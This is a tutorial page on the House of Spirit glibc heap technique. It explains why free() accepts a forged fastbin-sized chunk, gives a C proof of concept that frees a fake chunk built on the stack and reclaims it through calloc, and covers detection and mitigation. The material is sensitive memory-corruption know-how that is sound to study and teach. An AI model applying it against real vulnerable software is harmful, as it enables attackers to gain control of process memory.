# House of Spirit

> Free a *fake* fastbin-sized chunk you forged in writable memory (stack/bss/global) so the allocator hands that controlled region back on the next `malloc`/`calloc`.

## Mechanism

!!! note "Invariant: `free()` trusts the chunk header, not provenance"
    The House of Spirit abuses the fact that `free()` performs no check that a
    pointer actually originated from the heap. For a **fastbin-sized** request,
    `_int_free` (and the tcache path before it) validates the chunk almost
    entirely from metadata that the attacker supplies in-place:

    1. **Size class check.** The chunk's `size` field (read at `victim - 8`)
       must round to a fastbin/tcache size. On x86-64 a `size` of `0x40`
       services `malloc(0x30..0x38)`. The `PREV_INUSE` (bit 0) is *ignored* for
       fastbin-sized frees, but `IS_MMAPPED` (bit 1) and `NON_MAIN_ARENA`
       (bit 2) must be **clear**, otherwise `free` takes the munmap or
       `heap_for_ptr` path and crashes.

    2. **Next-chunk size sanity.** Modern glibc (`_int_free` and the fastbin
       path) reads the *next* chunk's size at `victim + (size & ~0x7) - 8`
       and requires it to satisfy
       `2*SIZE_SZ < next_size < av->system_mem` — i.e. `> 0x10` and
       `< 0x21000` (128 KiB default `system_mem` for the main arena). A value
       like `0x1234` passes. Without this forged "next size", glibc aborts with
       *"free(): invalid next size (fast)"*.

    3. **Alignment.** The fake chunk's *user* pointer must be 16-byte aligned,
       just like a real chunk, or `malloc` consistency checks and the
       allocator's alignment assumptions break.

    Because no list-membership or arena-ownership check is applied to a
    fastbin-sized free, an attacker who controls (a) a known target address and
    (b) the bytes at `target` (size field) and at `target + 0x40` (next size)
    can inject an arbitrary pointer into the fastbin/tcache freelist. The next
    request of the matching size returns that pointer: a near-arbitrary write
    primitive over the forged region.

## Walkthrough

The canonical shellphish/how2heap demo forges two adjacent fake chunks inside a
stack array and frees the first. We fill tcache first (7 frees) so the target
size routes to the **fastbin**, where the classic checks live.

```c
// gcc -no-pie spirit.c -o spirit   (glibc 2.39 demo)
#include <stdio.h>
#include <stdlib.h>
#include <assert.h>

int main(void) {
    setbuf(stdout, NULL);

    // Step 1: fill the 0x40 tcache bin so the next same-size free hits fastbin.
    void *chunks[7];
    for (int i = 0; i < 7; i++) chunks[i] = malloc(0x30);
    for (int i = 0; i < 7; i++) free(chunks[i]);

    // Step 2: forge the fake chunk in 16-byte-aligned writable memory.
    long fake_chunks[10] __attribute__((aligned(0x10)));
    fake_chunks[1] = 0x40;    // chunk->size : fastbin class, mmap/non-main bits clear
    fake_chunks[9] = 0x1234;  // next chunk->size : 0x10 < x < system_mem

    // Step 3: free the user pointer (&fake_chunks[2] == chunk header + 0x10).
    void *victim = &fake_chunks[2];
    free(victim);             // injects &fake_chunks[1] into the 0x40 fastbin

    // Step 4: reclaim it. calloc skips tcache, so it pulls straight from fastbin.
    void *allocated = calloc(1, 0x30);
    printf("calloc(0x30): %p, fake chunk: %p\n", allocated, victim);
    assert(allocated == victim);   // we own the stack region
    return 0;
}
```

!!! warning "Footguns"
    - **Off-by-one on the size field.** `malloc(0x30)` needs `size == 0x40`
      (request + header, rounded). Set the size for the *next request's*
      rounded class, not the literal request size.
    - **Forgetting `IS_MMAPPED`/`NON_MAIN_ARENA`.** Any stray high or low bit in
      `size` other than `PREV_INUSE` will divert `free` and abort.
    - **tcache.** Since glibc 2.26 the tcache intercepts the free first and does
      *not* perform the "next size" check, but it caps at 7 entries and (since
      2.29) checks the `key`/`e->key` for double-free. Filling tcache forces the
      classic fastbin path used in the original technique.

??? example "Expected output / gdb view"
    ```text
    calloc(0x30): 0x7ffe...c8b0, fake chunk: 0x7ffe...c8b0
    ```
    ```text
    pwndbg> p main_arena.fastbinsY[1]   # 0x40 bin after free(victim)
    $1 = (mfastbinptr) 0x7ffe...c8a0    # points at our fake chunk header
    ```
    The fastbin head now holds a *stack* address — proof the non-heap pointer
    was accepted.

## Detection

- A fastbin/tcache `fd` pointing outside any known heap arena (stack, bss, or
  mapped libc) is a strong indicator. Hardened allocators (e.g. glibc's
  `tcache` key, or Scudo/PartitionAlloc) reject frees of non-heap pointers.
- `MALLOC_CHECK_=3` and glibc's `__libc_free` non-canonical-pointer checks can
  surface some misaligned or wild frees at runtime.

## Mitigation

- glibc's *"free(): invalid next size (fast)"* and the `IS_MMAPPED`/arena bit
  checks already block naive variants; they only fail when the attacker fully
  controls both size fields.
- Newer glibc tcache `e->key` double-free detection and the requirement that
  freed tcache entries carry a valid key raise the bar for the tcache variant.
- Allocators that store metadata out-of-line (separate from user data) defeat
  in-place header forgery entirely.

## References

- [shellphish/how2heap — glibc_2.39/house_of_spirit.c](https://github.com/shellphish/how2heap/blob/master/glibc_2.39/house_of_spirit.c)
- [shellphish/how2heap — repository](https://github.com/shellphish/how2heap)
